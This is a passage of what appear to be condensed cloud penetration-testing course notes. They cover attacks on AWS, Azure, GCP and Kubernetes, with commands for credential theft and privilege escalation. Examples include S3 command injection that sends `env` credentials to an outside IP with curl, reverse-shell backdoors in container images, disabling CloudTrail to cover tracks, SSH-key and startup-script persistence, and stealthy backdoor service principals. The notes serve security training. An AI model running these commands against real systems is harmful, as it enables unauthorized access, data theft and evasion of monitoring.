- **Password Reuse:** Compromise one password → access other cloud services with same credentials; compromised website backend DB reveals password hashes/clear-text
- **Vulnerabilities in AWS-Hosted Applications:**
  - **Server-Side Request Forgery (SSRF):** Attacker targets internal EC2 metadata API via vulnerable web app; makes requests from EC2 instance; IAM instance profile attached to EC2 requests temporary AWS credentials via metadata API; attacker sends HTTP requests to metadata URL to gain temporary credentials
  - **Reading Local File:** AWS keys stored in config/log files; aws-cli credentials in home directory, keys in environment variable file; attacker with OS access reads credentials/keys
- **Exploiting Third-Party Software:** Compromise third-party password manager managing cloud services → high-level cloud access
- **Insider Threat:** Business associates, current/former employees with trusted access exploit cloud services using their credentials; direct code changes → information disclosure

### 50. HIJACKING MISCONFIGURED IAM ROLES USING PACU
Source: https://github.com
Open-source AWS exploitation framework; 1100+ wordlist of commonly used role names. Automatically alerts when role identified; identifies misconfigured roles, auto-assumes roles, exposes role credentials.

**Command:**
```
assume_role_enum.py [-h] [-p PROFILE] [-w WORD_LIST] -I ACCOUNT_ID
```
Requires target account ID to assume role. Discovers restricted roles and misconfigured roles (e.g., "APIGateway"); assumes role and exposes credentials in JSON format.

### 51. SCANNING AWS ACCESS KEYS USING DUMPSTERDIVER
Source: https://github.com
Examines large volume of file types scanning hardcoded secret keys (AWS access, SSL, Microsoft Azure keys). Generates conditional-based search rules.

**Command:**
```
DumpsterDiver.py [-h] -p LOCAL_PATH [-r] [-a] [-s] [-l [0,3]] [-o OUTFILE] [--min-key MIN_KEY] [--max-key MAX_KEY] [--entropy ENTROPY] [--min-pass MIN_PASS] [--max-pass MAX_PASS] [--pass-complex {1,2,3,4,5,6,7,8,9}] [--grep-words GREP_WORDS [GREP_WORDS ...]] [--exclude-files EXCLUDE_FILES [EXCLUDE_FILES ...]] [--bad-expressions BAD_EXPRESSIONS [BAD_EXPRESSIONS ...]]
```

**Options:**
- `-p LOCAL_PATH`: Path to folder containing files to analyze
- `-r, --remove`: Remove files not containing secret keys
- `-a, --advance`: Analyze files using rules in 'rules.yaml'
- `-s, --secret`: Analyze files for hardcoded passwords
- `-o OUTFILE`: Generate output in JSON format

**Example Commands:**
```
dumpsterDiver -p /path/to/scan                                  # Scan directory for potential secrets
dumpsterDiver -p /path/to/scan -e AWS_KEY                       # Scan directory for AWS keys
```
Searches for strings like `AKIA` followed by 16 alphanumeric characters (standard AWS access key format).

### 52. EXPLOITING DOCKER CONTAINERS ON AWS USING CCAT (CLOUD CONTAINER ATTACK TOOL)
Source: https://github.com
Uses compromised AWS credentials to exploit Amazon ECS and ECR.

**Steps:**
1. **Abuse AWS credentials:** Browse AWS cloud, identify available ECR repositories; CCAT "Enumerate ECR" module lists ECR repository details
2. **Pull target Docker image:** Detect and pull Docker image from target organization; CCAT "Pull Repos from ECR" module
3. **Create backdoor image:** Create and embed reverse shell backdoor in target Docker image; CCAT "Docker Backdoor" module replaces default CMD command
4. **Push backdoor Docker image:** Push modified image back to ECR repository; CCAT "Push Repos to ECR" module

### 53. EXPLOITING SHADOW ADMINS IN AWS
**Concept:** User accounts with specific permissions allowing attackers to penetrate cloud network. Exploited after gaining some access; abuse shadow admin permissions to escalate privileges and gain control.

**Techniques:**
| Technique | Permission Abused | Description |
|-----------|-------------------|-------------|
| Elevating Access Permissions | Microsoft.Authorization/elevateAccess/Action | Elevate privileges to admin account |
| Modifying Existing Roles | Microsoft.Authorization/roleDefinitions/write | Modify existing role, create new admin accounts |
| Creating New Accounts | Microsoft.Authorization/roleAssignments/write | Assign new roles for privileged accounts |

**Custom roles:** Leverage custom roles to create shadow admin accounts (e.g., "Storage Team Leader" = full subscription admin). Abuse `Microsoft.Authorization/roleAssignments/*` via AssignableScopes subscription to assign additional permissions.

**Tools:** SkyArk, Red-Shadow

**SkyArk:**
Source: https://github.com
Two scanning modules: AWStealth and AzureStealth. Discovers entities (users, groups, roles) with most sensitive/risky permissions.

### 54. GAINING ACCESS BY EXPLOITING SSRF VULNERABILITIES (AWS)
**Concept:** Exploit SSRF in web app hosting cloud service to retrieve AWS credentials for a role, add credentials to local aws-cli, retrieve user account details from S3 buckets, gain access and exfiltrate data from all buckets related to account. Requires target web app using HTTP with SSRF vulnerability in GET variable called `url`.

**Steps:**
1. **Exploiting SSRF to retrieve AWS IAM credentials:** Exploit SSRF to access cloud metadata services (AWS EC2), retrieve AWS access keys for role; find and synchronize S3 buckets to local host; gain access to bucket data
2. **Adding credentials to local aws-cli:** `aws configure`
3. **Gaining access to data in S3 buckets:**
   ```
   aws sts get-caller-identity --profile stolen_profile           # Retrieve user ID, account number, ARN
   aws s3 ls --profile stolen_profile                              # List all buckets for account
   aws s3 sync s3://bucket-name /home/attacker/localstash/targetcloud/ --profile stolen_profile   # Sync/download bucket data
   ```

### 55. ATTACKS ON AWS LAMBDA

**Black-Box Scenario:** Attacker makes assumptions about feature without prior info about internal systems.

**Steps:**
1. Attacker accesses misconfigured S3 bucket without credentials; bucket may contain organizational files
2. Attacker uploads files to S3, rechecks configurations
3. Once files uploaded, tags of individual files calculated using Lambda function
4. Attacker exfiltrates cloud credentials of account, starts enumeration for higher privileges

**Commands:**
```
aws s3 ls prod-file-bucket-eu                                         # List objects in bucket
aws s3api get-object-tagging --bucket prod-file-bucket-eu --key config161.zip   # Check assigned tags
aws s3 cp config.zip 's3://prod-file-bucket-eu/screen;curl -X POST -d "testCurl" [Target IP]:443;'   # Create connection to EC2, execute arbitrary commands
aws s3 cp config.zip 's3://prod-file-bucket-eu/screen;curl -X POST -d "`env`" [Target IP]:443;.zip'   # Extract AWS credentials via env
```

**White-Box Scenario:** Attacker holds prior info about environment.

**Steps:**
1. Attacker obtains sensitive info (user credentials) via phishing/social engineering
2. Attacker obtains info about roles/policies associated with compromised account; focuses on misconfigured S3 bucket
3. Attacker lists Lambda functions, obtains info about functions
4. With info and credentials, downloads associated Lambda code for vulnerability detection/exploitation
5. Lambda function exploited to launch further attacks

**Commands:**
```
aws iam list-attached-user-policies --user-name operator                 # Check user policies
aws lambda list-functions                                                # List Lambda functions, identify role
aws lambda get-function --function-name corpFuncEasy                     # Get function info + code download link
```

### 56. AWS IAM PRIVILEGE ESCALATION TECHNIQUES
Source: https://rhinosecuritylabs.com

| Technique | Permission Required | Description |
|-----------|---------------------|-------------|
| Create a new policy version | iam:CreatePolicyVersion | Create new version of IAM policy with custom permissions; set as default with `--set-as-default` flag without iam:SetDefaultPolicyVersion; gain administrator access |
| Assign default policy version to existing version | iam:SetDefaultPolicyVersion | Abuse existing unused policies with non-default versions; change default version to other existing version; elevate to permissions of unused policy |
| Create EC2 instance with existing instance profile | iam:PassRole + ec2:RunInstances | Create new EC2 instance with existing instance profile; access OS; abuse instance to login and access AWS keys from instance metadata; get all access permissions of instance profile |
| Create a new user access key | iam:CreateAccessKey | Create access key IDs and secret access keys for other users; same access level as user |
| Create/update login profile | iam:CreateLoginProfile / iam:UpdateLoginProfile | Create new login profiles for AWS console or change login profiles of other users; elevated to user profile privileges |
| Attach a policy to user/group/role | iam:AttachUserPolicy / AttachGroupPolicy / AttachRolePolicy | Attach policy to user adding permissions to attacker's policy; manipulate policies, elevate to group/role level |
| Create/update inline policy for user/group/role | iam:PutUserPolicy / PutGroupPolicy / PutRolePolicy | Create/update inline policy for user/group/role; gain full administrator privileges |
| Add a user to a group | iam:AddUserToGroup | Add self to existing IAM user group; gain group privileges |

### 57. CREATING BACKDOOR ACCOUNTS IN AWS
**Concept:** Create rogue AWS account; abuse existing resources by modifying policies or exploiting resources via APIs and AWS Resource Access Manager (RAM).

**Tools:** Endgame, Pacu

**Endgame:**
Source: https://github.com
Exploitation framework gaining control over existing AWS cloud platform through rogue account; creates backdoor accounts. Post-exploitation tool requiring AWS API credentials for target user account with privileges to modify resource policies.

**Commands:**
```
endgame list-resources -s iam                                           # List IAM resources with user account
endgame list-resources --service s3                                      # List S3 buckets
endgame list-resources --service all                                     # List resources across services
endgame expose --service iam --name test-resource-exposure               # Create backdoor to specific resource
```

### 58. MAINTAINING ACCESS AND COVERING TRACKS ON AWS — CLOUDTRAIL MANIPULATION
**Concept:** CloudTrail monitors user activities. By default disabled; administrator must explicitly enable. Attackers disable logging by pausing CloudTrail, resume after attack.

**Commands:**
```
aws CloudTrail stop-logging --name targetcloud_trail --profile administrator       # Stop logging via CloudTrails
aws CloudTrail get-trail-status --name targetcloud_trail --profile administrator   # Get trail status
aws CloudTrail start-logging --name targetcloud_trail --profile administrator      # Re-enable logging after attack
aws CloudTrail delete-trail --name targetcloud_trail --profile administrator       # Permanently remove trails
aws s3 rb s3://[Bucket_Name or Bucket_Reference] --force --profile administrator   # Delete bucket storing trails
```

**Other track-covering techniques:**
- Encrypting cloud trails using a new key
- Moving trails to a new S3 bucket
- Using AWS Lambda function to delete new trail entries

**Persistence techniques (after clearing logs):**
- Manipulating user data associated with EC2 instance with privileged access rights
- Creating new EC2 instances depending on AMI by assigning privileged role
- Inserting backdoor to existing Lambda function (e.g., function creates new user once invoked)
- Manipulating access keys using Lambda functions (rabbit_lambda, cli_lambda, backdoor_created_users_lambda)

### 59. ESTABLISHING PERSISTENCE ON EC2 INSTANCES

| Technique | Steps/Commands |
|-----------|----------------|
| **Creating Backdoor Users** | Step 1: Gain initial access to EC2 with sufficient privileges<br>Step 2: Create new IAM user/role with admin permission:<br>`aws iam create-user --user-name [Username]`<br>`aws iam attach-user-policy --user-name [Username] --policy-arn arn:aws:iam::aws:policy/AdministratorAccess`<br>Step 3: Store access keys securely for future logins |
| **Altering Startup Scripts** | Step 1: Gain root/sudo access to EC2<br>Step 2: Modify startup scripts (/etc/rc.local, /etc/init.d/, systemd service files) to include malicious code:<br>`echo "/path/to/malicious/script.sh" >> /etc/rc.local`<br>Step 3: `chmod +x /path/to/malicious/script.sh` |
| **SSH Key Injection** | Step 1: Access target EC2 with sufficient privileges<br>Step 2: Add attacker's SSH public key to `~/.ssh/authorized_keys`:<br>`echo "ssh-rsa AAAAB3... attacker_key" >> ~/.ssh/authorized_keys` |
| **Installing Rootkits** | Deploy rootkits to hide malicious processes/files from standard monitoring tools |
| **Leveraging IAM Roles** | Step 1: Enumerate existing IAM roles with elevated privileges<br>Step 2: Assume existing role, create new one with similar privileges:<br>`aws iam create-role --role-name [Role-name] --assume-role-policy-document file:// Test-Role-Trust-Policy.json`<br>`aws iam attach-role-policy --role-name [Role-name] --policy-arn arn:aws:iam::aws:policy/AdministratorAccess`<br>Step 3: Use new role to access other AWS resources |

### 60. LATERAL MOVEMENT: MOVING BETWEEN AWS ACCOUNTS AND REGIONS
**Steps:**
1. Attacker identifies IAM roles using permissive policies or trust relationships allowing cross-account/cross-region actions:
   ```
   aws iam list-roles
   aws iam get-role --role-name [role-name]
   ```
2. Attacker assumes IAM role in target account:
   ```
   aws sts assume-role --role-arn arn:aws:iam::[target-account-id]:role/[role name] --role-session-name [session name]
   ```
   Returns temporary security credentials (access key ID, secret access key, session token).
3. Attacker configures AWS CLI with temporary credentials:
   ```
   export AWS_ACCESS_KEY_ID=[AccessKeyId]
   export AWS_SECRET_ACCESS_KEY=[SecretAccessKey]
   export AWS_SESSION_TOKEN=[SessionToken]
   ```
4. Attacker enumerates resources/permissions of target account:
   ```
   aws s3 ls
   aws iam list-attached-user-policies --user-name [assumed user name]
   aws iam list-attached-role-policies --role-name [assumed role name]
   ```
5. Attacker enumerates all AWS regions:
   ```
   aws ec2 describe-regions
   aws ec2 describe-instances --region [region name]
   ```
6. Attacker accesses/exploits resources in different regions:
   ```
   aws s3api list-buckets --query [filter]
   ```
   Can launch new EC2 instances in other regions to expand attack footprint.

### 61. AWSGOAT — VULNERABLE AWS INFRASTRUCTURE
Source: https://github.com
Vulnerable AWS infrastructure for practicing cloud exploitation. Realistic hands-on environment with vulnerabilities simulating real-world scenarios.

**Scenarios:**
- **SQL Injection:** Exploit vulnerability in web app hosted within AWSGoat to perform SQL injection
- **ECS Breakout and Instance Metadata:** Exploit container vulnerabilities to escape confines, access underlying host, target instance metadata service to retrieve IAM credentials
- **Server-Side Request Forgery:** Perform SSRF to retrieve /etc/passwd from Lambda execution environment, compromise environment, create new user with administrator privileges
- **IAM Privilege Escalation:** Escalate privileges to gain administrator-level access on AWS account
- **File Upload and Task Metadata:** Obtain shell by exploiting file upload vulnerability, retrieve AWS credentials from task metadata for unauthorized access/control

---

## PART 8: AZURE HACKING

### 62. AZURE RECONNAISSANCE USING AADINTERNALS
Source: https://github.com
PowerShell module for administering Azure AD and Office 365. Tools for reconnaissance, exploitation, post-exploitation in Azure AD context.

**Steps:**
```
Import-Module .\AADInternals.psm1                                    # Install and import module
Invoke-AADIntReconAsOutsider -Domain [domain name] \| Format-Table   # Start tenant recon; fetches verified domains + type
Get-AADIntLoginInformation -Domain [domain name]                     # Return login info for user/domain
Get-AADIntTenantDomains -Domain [domain name]                        # Return all registered domains from tenant
```

**Additional Commands:**
| Command | Description |
|---------|-------------|
| Get-AADIntEndpointInstances | Returns Office 365 instances and info on latest changes |
| Get-AADIntEndpointIps -Instance WorldWide | Returns Office 365 IP addresses and URLs for instance |
| Get-AADIntTenantDetails | Returns details for given tenant |
| Get-AADIntTenantID -Domain [domain name] | Returns tenant ID for user/domain/access token |
| Get-AADIntKerberosDomainSyncConfig -AccessToken | Fetches tenant's Kerberos domain sync config via Azure AD Sync API |
| Invoke-AADIntReconAsInsider | Invokes recon as an insider |
| Get-AADIntOpenIDConfiguration -Domain [domain name] | Returns OpenID config for user/domain |
| Get-AADIntServiceLocations \| Format-Table | Shows tenant's true service locations |
| Get-AADIntServicePlans \| Format-Table | Returns tenant's service plans (name, id, status, first assigned) |
| Get-AADIntSubscriptions | Returns tenant's subscription details (name, id, licenses, created) |
| Get-AADIntCompanyTags -Domain [domain name] | Returns tags attached to tenant |
| Get-AADIntSyncConfiguration | Returns synchronization details |
| Get-AADIntTenantAuthPolicy | Returns tenant's authorization policy (user/guest settings) |
| Get-AADIntComplianceAPICookies | Returns cookies used with compliance API functions |
| Get-AADIntAzureADPolicies | Shows Azure AD policies |

### 63. IDENTIFYING AZURE SERVICES AND RESOURCES
**Tools:** Azure CLI, MicroBurst

**MicroBurst Steps:**
```
Import-Module .\MicrosBurst.psm1                                         # Import MicroBurst module into authenticated AZ module PowerShell session
New-Item -Name "microburst_output" -ItemType "directory"                 # Create output folder
Get-AzDomainInfo -Verbose -Folder microburst-output                      # Execute MicroBurst function for Azure services/resource enumeration
explorer microburst-output                                               # Open output folder via file explorer
```
Output stored in CSV/text files in output folder. Requires Reader role (at minimum) for Azure AD and ARM permissions; no local admin privileges needed.

### 64. ENUMERATING AZURE ACTIVE DIRECTORY (AD) ACCOUNTS

**Tool: AzureGraph**
Source: https://github.com
Azure AD information-gathering tool using Microsoft Graphs. Obtains users, devices, applications, domains. Queries data through API via PowerShell console; download all info for offline use.

**Enumerating Azure AD Accounts:**
```powershell
gr <- create_graph_login()                                    # Authenticate with AAD, create new login session
gr$list_users()                                               # View all users in Azure AD tenant
me <- gr$get_user("username")                                 # Retrieve info about authenticated user
head(me$list_group_memberships()                               # View group authenticated user belongs to
me$list_owned_objects(type="application_name")                 # Retrieve applications owned by authenticated user/account
```

### 65. PASSWORD SPRAYING (AZURE AD)
**Concept:** Automated password guessing for Azure AD accounts; logon attempts against all user accounts simultaneously using single password; avoids lockouts. High success if on-premises and cloud accounts use same password without MFA.

**Tool: Spray365**
Source: https://github.com
Identifies valid credentials for Microsoft accounts (Office 365/Azure AD). Generates execution plan, sprays, reviews results.

**Steps:**
```
python spray365.py generate normal -ep [execution_plan_filename] -d [domain_name] -u [file_containing_usernames] -pf [file_containing_passwords]   # Generate execution plan
python3 spray365.py spray -ep [execution_plan_filename]                                        # Spray credentials with execution plan
python3 spray365.py review [spray_results_json_filename]                                       # Review results of spraying operation
```

### 66. IDENTIFYING ATTACK SURFACE USING STORMSPOTTER
Source: https://github.com
Maps Azure and Azure AD objects; creates visual graph of resources in Azure subscription. Observes attack surfaces, finds lateral movement paths within tenant.

**Stormcollector Commands:**
```
python3 sscollector.pyz cli                                              # Run Stormcollector in CLI mode
python3 sscollector.pyz spn -t [tenant] -c [clientID] -s [clientSecret]   # Run using service principal name for authentication
    -t [tenant]: Azure tenant ID
    -c [clientID]: Client ID of service principal
    -s [clientSecret]: Client secret of service principal
```
CLI mode uses current Azure CLI authentication; SPN mode requires specific credentials. After authentication, enumerate resources, configurations, security gaps within Azure subscription.

### 67. COLLECTING DATA FROM AZUREAD AND AZURERM USING AZUREHOUND
Source: https://github.com
Collects info from Azure AD and AzureRM; import into BloodHound for visualization. Auth methods: user credentials, JWT, refresh token, service principal secret/certificate.

**Steps:**
```
azure-hound list -u "$USERNAME" -p "$PASSWORD" -t "$TENANT"              # Print all Azure tenant data to stdout
azurehound list -u "$USERNAME" -p "$PASSWORD" -t "$TENANT" -o "mytenant.json"   # Print tenant data to JSON file
azurehound configure                                                      # Start data collection service for BloodHound
azurehound start
```
Follow prompts after `azurehound configure`.

### 68. ACCESSING PUBLICLY EXPOSED BLOB STORAGE USING GOBLOB
Source: https://github.com
Lightweight, fast enumeration tool for discovering sensitive info exposed publicly in Azure blobs.

**Steps:**
```
./goblob [storageaccountname]                        # Enumerate public Azure blob storage URLs for single storage account
./goblob -accounts accounts.txt                      # Enumerate for multiple storage accounts (file with account names)
./goblob -accounts accounts.txt -containers wordlists/goblob-folder-names.txt   # Enumerate custom list of blob container names
./goblob -accounts accounts.txt -containers wordlists/goblob-folder-names.txt -output results.txt   # Print output to file
```

### 69. IDENTIFYING OPEN NETWORK SECURITY GROUPS (NSGS) IN AZURE
**Azure Portal:**
1. Navigate to Azure Portal
2. Left menu → "All services" → search "Network security groups"
3. Select NSG from list
4. NSG settings → "Inbound security rules" or "Outbound security rules"
5. Check rules allowing access from 0.0.0.0/0 (unrestricted traffic)

**Azure CLI:**
```
az network nsg list --out table                                          # View all NSGs (names, resource groups, locations)
az network nsg show --resource-group [ResourceGroupName] --name [NSGName]   # Detailed info about specific NSG including rules
az network nsg rule list --resource-group [ResourceGroupName] --nsg-name [NSGName] --output table   # List security rules within NSG
az network nsg rule list --resource-group [ResourceGroupName] --nsg-name [NSGName] --query "[?direction=='Inbound' && sourceAddressPrefix=='*']" --output table   # Filter rules allowing inbound from any IP (0.0.0.0/0)
```

### 70. EXPLOITING MANAGED IDENTITIES AND AZURE FUNCTIONS
**Concept:** Exploit managed identity to authenticate with any service allowing Azure AD authentication without managing login details. Gain unauthorized access to resources, execute malicious code, exfiltrate data by impersonating legitimate services.

**Steps:**
```
Step 1: curl "$IDENTITY_ENDPOINT?resource=https://management.azure.com/&api-version=2017-09-01" -H secret:$IDENTITY_HEADER
    # Abuse command-injection on web app (Azure Function) to access $IDENTITY_ENDPOINT, obtain access token and client ID
Step 2: Install-Module -Name Az -Repository PSGallery -Force
        Connect-AzAccount -AccessToken [access_token] -AccountId [client_id]
    # Install Azure PowerShell module, authenticate using obtained access token
Step 3: Get-AzResource                                               # List resources managed identity has access to
Step 4: Get-AzStorageAccountKey -ResourceGroupName "[resource_group]" -AccountName "[account_name]"   # Check storage account keys permission
Step 5: Use obtained keys to connect to storage account through Azure Storage Explorer
Step 6: Look for containers in storage account (web app container + sensitive info container)
```

### 71. PRIVILEGE ESCALATION USING MISCONFIGURED USER ACCOUNTS IN AZURE AD
**Steps:**
1. Attacker discovers normal user account in Azure AD using Bloodhound or AzureHound
2. `Connect -AzureAD` — Set up Azure AD PowerShell module, login with normal user account
3. Create self-signed certificate key credential:
   ```powershell
   $pwd = [password]
   $path = [thumbprint]
   Export-PfxCertificate -cert $path -FilePath [path_to_save_.pfx file] -Passsword $pwd
   ```
4. Upload self-signed certificate into Azure AD in certificate portion of registered application
5. Escalate privileges of normal user to Global Administrator:
   ```powershell
   Connect -AzureAD -TenentId [tenant_id] -ApplicationId [app_id] -CertificateThumbPrint [thumbprint]
   Add-AzureADDirectoryRoleMember -RefObjectId [normaluser_object ID] -ObjectId [Globaladmin_ID]
   ```
6. Open Azure AD, verify role assigned to normal user is Global Administrator; further exploit Azure AD with elevated privileges

Note: Steps 3–5 require significant privileges (administrators or high-level directory management permissions).

### 72. CREATING PERSISTENT BACKDOORS IN AZURE AD USING SERVICE PRINCIPALS
**Concept:** Maintain persistent access to cloud resources without traces. Leverage Azure AD roles to create backdoors by assigning controlled user/service principal to privileged roles. Tools: Azure CLI, PowerShell, BloodHound.

**Steps:**
```
Step 1: az role definition list --output table                       # Identify target role in Azure environment
Step 2: az ad sp create-for-rbac --name [service-principal-name]     # Create new service principal (returns client ID and secret)
Step 3: az role assignment create --assignee [service-principal-id] --role [role-name]
        # Example: az role assignment create --assignee [service-principal-id] --role "Owner"
Step 4: az role assignment list --assignee [service-principal-id] --output table   # Verify role assignment
Step 5: Use legitimate naming conventions (e.g., "ProductionServicePrincipal") to look less suspicious
        az ad sp credential reset --name [service-principal-id]      # Rotate credentials periodically
```
Assign multiple roles to different service principals; periodically rotate credentials to avoid detection. Requires Directory.ReadWrite.All and RoleManagement.ReadWrite.Directory permissions.

### 73. EXPLOITING VNET PEERING CONNECTIONS
**Concept:** Virtual Network (VNet) peering enables connection/communication between VMs for sharing info. Attackers exploit VNet to move laterally, gain illegitimate access to crucial resources, exfiltrate data, maintain persistence.

**Commands:**
```
Step 1: az network vnet peering create -g TargetResourceGroup -n AttackerVnetToTargetVnet --vnet-name AttackerVnet --remote-vnet TargetVnetId --allow-vnet-access
    # Create unauthorized peering connections; establish network paths to traverse VNet to another
Step 2: az network vnet peering update -g TargetResourceGroup -n AttackerVnetToTargetVnet --vnet-name AttackerVnet --set allowForwardedTraffic=true
    # Enable traffic forwarding; allow traffic from compromised VMs to traverse peered VNet
Step 3: az network vnet peering update -g TargetResourceGroup -n AttackerVnetToTargetVnet --vnet-name AttackerVnet --set useRemoteGateways=true
    # Initiate remote gateway usage; leverage target VNet gateway to access additional networks/on-premise resources
Step 4: az network vnet peering update -g TargetResourceGroup -n AttackerVnetToTargetVnet --vnet-name AttackerVnet --set allowGatewayTransit=true
    # Enable gateway transit; use VPN gateway of target VNet to access network
Step 5: az network vnet peering delete -g TargetResourceGroup -n TargetVnetToAnotherVnet --vnet-name TargetVnet
    # Delete legitimate peerings; disrupt normal network paths, force traffic through compromised/malicious paths
Step 6: az network vnet peering sync -g TargetResourceGroup -n AttackerVnetToTargetVnet --vnet-name AttackerVnet
    # Synchronize peering connections; enforce configurations
```

### 74. AZUREGOAT — VULNERABLE AZURE INFRASTRUCTURE
Source: https://github.com
Vulnerable-by-design Azure infrastructure showcasing OWASP Top 10 (2021) web app security risks and common misconfigurations in App Functions, CosmosDB, Storage Accounts, Automation, Identities. Multiple escalation paths; black-box testing approach.

**Scenarios:**
- **Insecure Direct Object Reference:** Leverage IDOR to exploit target user's account, change passwords
- **Server-Side Request Forgery (SSRF):** Execute SSRF to abuse server functionality accessing/modifying resources
- **Security Misconfiguration:** Identify security misconfigurations for accessing sensitive info from Azure resource groups; fetch storage container component list, explore open ports
- **Privilege Escalation:** Leverage misconfiguration, escalate privileges to resource group owner

---

## PART 9: GCP HACKING

### 75. ENUMERATING GCP RESOURCES USING GOOGLE CLOUD CLI

**Organizations, Projects, Cloud Storage Buckets:**
```
gcloud organizations list                                               # List organizations accessible by target user account
gcloud resource-manager folders list --organization=[organization_id]   # View folders user has access within organization
gcloud projects list                                                    # Identify active projects (owner/editor/browser/viewer permission)
gcloud gsutil ls                                                        # List all cloud storage buckets within default project
    # Use -p flag with project_id for buckets in particular project
gcloud iam get gs://[bucket_name]                                       # Retrieve permissions on specific cloud storage bucket
gcloud ls gs://[bucket_name]                                            # Find bucket content (objects, subdirectories)
    # Use -r option to recursively list bucket contents
```

**Service Accounts:**
```
gcloud iam service-accounts list                                        # List all service accounts in current project
    # Use --project flag for specific project
gcloud projects get-iam-policy [project-id] --flatten="bindings[].members" --format='table(bindings.role)' --filter="bindings.members:[service account email]"
    # Find all roles associated with a service account
gcloud auth print-access-token --impersonate-service-account=[service-account-email]   # Retrieve access token for target account
```

**Compute Engine and Cloud SQL Instances:**
```
gcloud compute instances list                                           # Identify all Compute Engine instances in project
gcloud compute instances describe [instance] --Zone [zone]              # Retrieve all data for VM instance in specific zone
gcloud compute instances describe INSTANCE_NAME --zone=[zone] --format="table(serviceAccounts.scopes)"   # List service accounts associated with instance
gcloud sql instances list                                               # View SQL instances in current project
gcloud sql databases list --instance=[instance_name]                    # Enumerate SQL databases in project
```

**IAM Roles and Policies:**
```
gcloud iam roles list [--show-deleted] [--organization=[organization]] [--project=[project_id]]   # List predefined/custom roles
gcloud iam roles describe [role_id] [--organization=[organization]] [--project=[project_id]]      # Retrieve metadata/permissions of specified IAM role
gcloud organizations get-iam-policy [organization_id]                  # Get IAM policies for organization
gcloud projects get-iam-policy [project id]                             # Get IAM policies for project
gcloud resource-manager folders get-iam-policy [folder_id]              # Get IAM policies for folder
```

### 76. ENUMERATING GOOGLE CLOUD SERVICES USING GCP_SERVICE_ENUM
Source: https://github.com
Python script discovering GCP services (Compute Engine instances, Cloud Storage buckets). Identifies publicly accessible resources/misconfigurations using service account key file.

**Command:**
```
gcp_enum_services.py -f [service account key file] --output-file [output file]
```

### 77. ENUMERATING GCP RESOURCES USING GCP SCANNER
Source: https://github.com
Determines level of access credentials possess within GCP; evaluates impact of compromised VMs, containers, service accounts, OAuth2 token keys. Supports GCE, GCS, GKE, App Engine, Cloud SQL, BigQuery, Spanner, Pub/Sub, Cloud Functions, BigTable, CloudStore, KMS, Cloud Services. Extracts/uses credentials: GCP VM instance metadata, user credentials from gcloud profiles, OAuth2 Refresh Tokens with cloud-platform scope, GCP service account keys in JSON.

**Command:**
```
python3 scanner.py -o [output file] -g [Gcloud profile path]
    -o: Output file for results
    -g: Path to gcloud profile with credentials
```

### 78. ENUMERATING GOOGLE CLOUD STORAGE BUCKETS USING CLOUD_ENUM
Source: https://github.com
Multi-cloud OSINT tool enumerating public resources across AWS, Azure, GCP. Retrieves info from open/public GCP buckets, Firebase Realtime Databases, Google App Engine sites, cloud functions, open Firebase apps.

**Command:**
```
cloud_enum.py -k [keyword] --disable-aws --disable-azure
    # --disable-aws and --disable-azure skip Azure/Amazon checks for faster Google Storage Bucket checks
```

### 79. GRAYHATWARFARE
Identifies and accesses publicly accessible storage buckets on Google Cloud Platform.

### 80. ENUMERATING PRIVILEGE ESCALATION VULNERABILITIES USING GCP PRIVILEGE ESCALATION SCANNER
Source: https://github.com
Python script identifying privilege escalation vulnerabilities within GCP. Evaluates IAM policies/permissions across resources to detect misconfigurations/weaknesses.

**Steps:**
```
Step 1: python3 enumerate_member_permissions.py --project-id test-[project ID]
    # List all permissions of each member within targeted GCP project
Step 2: python3 check_for_privesc.py
    # Scan for potential privilege escalation vulnerabilities using enumerated permissions
Step 3: Output files:
        all_org_folder_proj_sa_permissions.json  # All members and associated permissions within project
        privesc_methods.txt                      # Identified privilege escalation methods
        setIamPolicy_methods.txt                  # Methods involving setting IAM policies for privilege escalation
```
Requires read/manage permissions on IAM resources.

### 81. ESCALATING PRIVILEGES OF GOOGLE STORAGE BUCKETS USING GCPBUCKETBRUTE
Source: https://rhinosecuritylabs.com
Script-based tool enumerating Google storage buckets, determining access, checking privilege escalation. Checks bucket policy via direct HTTP request to `https://www.googleapis.com/storage/v1/b/BUCKETNAME/iam`; if "allUsers" or "allAuthenticatedUsers" can read bucket policy, valid response returned; otherwise access denied. Uses TestIamPermissions API with bucket name + permission list.

### 82. MAINTAINING ACCESS: CREATING BACKDOORS WITH IAM ROLES IN GCP
**Concept:** Set up persistent access methods allowing attacker to regain access even if initial entry point detected/removed.

**Steps:**
```
Step 1: gcloud iam roles create [ROLE_NAME] --project=[PROJECT_ID] --file=role-definition.yaml
    # Create new role with elevated permissions from role-definition.yaml
Step 2: gcloud projects add-iam-policy-binding [PROJECT_ID] --member=serviceAccount:[SERVICE_ACCOUNT]@[PROJECT_ID].iam.gserviceaccount.com --role=roles/[ROLE_NAME]
    # Assign newly created role to service account for future access
```
Requires escalation to administrative level first.

### 83. GCPGOAT — VULNERABLE GCP INFRASTRUCTURE
Source: https://github.com
Vulnerable-by-design GCP infrastructure for testing/improving attacking skills by exploiting common misconfigurations/vulnerabilities (XSS, SSRF, weak storage bucket, IAM privilege escalation). Highlights OWASP Top 10 (2021) and misconfigurations in IAM, storage buckets, cloud functions, Compute Engine.

**Scenarios:**
- **Server-Side Request Forgery (SSRF):** Perform SSRF, fetch source code file from cloud function, dump database to overtake admin account of target blog application
- **Misconfigured Storage Bucket Policies:** Use misconfigured bucket policies to gain admin access to bucket
- **Lateral Movement:** Find credential for low-privileged VM instance from dev bucket, access other high-privileged Compute Instances through low-privileged machine

---

## PART 10: CONTAINER AND KUBERNETES HACKING

### 84. INFORMATION GATHERING USING KUBECTL
**Commands:**
```
kubectl get pods                                          # List all pods in Kubernetes cluster
kubectl describe pod [pod-name]                           # Detailed info about specific pod
kubectl logs [pod-name]                                   # Dump logs of specific pod
kubectl get services                                      # Display all services in cluster
kubectl describe services                                 # Detailed info about services
kubectl get deployment                                    # Display all deployments in cluster
kubectl describe deployment [deployment-name]             # Detailed info about specific deployment
kubectl get serviceaccounts                               # Display all service accounts in cluster
kubectl describe serviceaccounts                          # Detailed info about service accounts
```

### 85. ENUMERATING REGISTRIES
**Commands:**
```
docker login [registry-url]                               # Log in to registry
curl -s https://hub.docker.com/v2/repositories/[username]/     # List repositories for user/org
curl -u [username]:[password] https://[registry-url]/v2/_catalog   # List images in Docker registry (registry API)
curl -u [username]:[password] https://[registry-url]/v2/[image-name]/tags/list   # List tags for image
```

### 86. CONTAINER/KUBERNETES VULNERABILITY SCANNING

**Tool: Trivy**
Source: https://github.com
